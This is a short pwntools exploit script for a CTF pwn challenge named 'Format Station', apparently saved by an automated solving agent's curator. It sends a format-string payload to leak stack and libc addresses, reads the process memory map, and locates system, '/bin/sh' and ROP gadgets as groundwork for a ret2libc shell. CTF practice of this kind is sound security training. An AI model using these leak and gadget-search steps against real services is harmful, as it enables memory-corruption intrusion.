# Auto-curated by CHYing-agent ScriptCurator
# Origin challenge: pwn_Pwn_02.Format_Station_格式化空间站
# Source: poc_20260523_140253.py
# Language: python
# Score: 6
# Reasons: 脚本扩展名可执行; 包含可复用解题关键词: decode, extract; 使用常见 CTF 编程/攻击库或接口
# Curated at: 2026-05-29T15:49:19+08:00
# Digest: b234cd169bfe

from pwn import *
context.log_level='error'
elf=ELF('extracted_zip/format_station')
libc=ELF('extracted_zip/libc.so.6')
for preload in [None, 'extracted_zip/libc.so.6']:
    io=process('extracted_zip/format_station', env=({'LD_PRELOAD':'./extracted_zip/libc.so.6'} if preload else {}))
    pid=io.pid
    io.recvuntil(b'Send your format beacon:')
    io.sendline(b'%1$p.%9$p.%11$p.%13$p')
    out=io.recvuntil(b'Send your access packet:',timeout=2).decode(errors='ignore')
    maps=open(f'/proc/{pid}/maps').read()
    print('--- preload',preload,'pid',pid,'---')
    print(out)
    for line in maps.splitlines():
        if 'libc' in line or 'format_station' in line:
            print(line)
    io.close()
print('libc symbols',hex(libc.symbols['system']), hex(next(libc.search(b'/bin/sh'))))
rop=ROP(libc)
print('libc pop rdi', hex(rop.find_gadget(['pop rdi','ret']).address), 'ret', hex(rop.find_gadget(['ret']).address))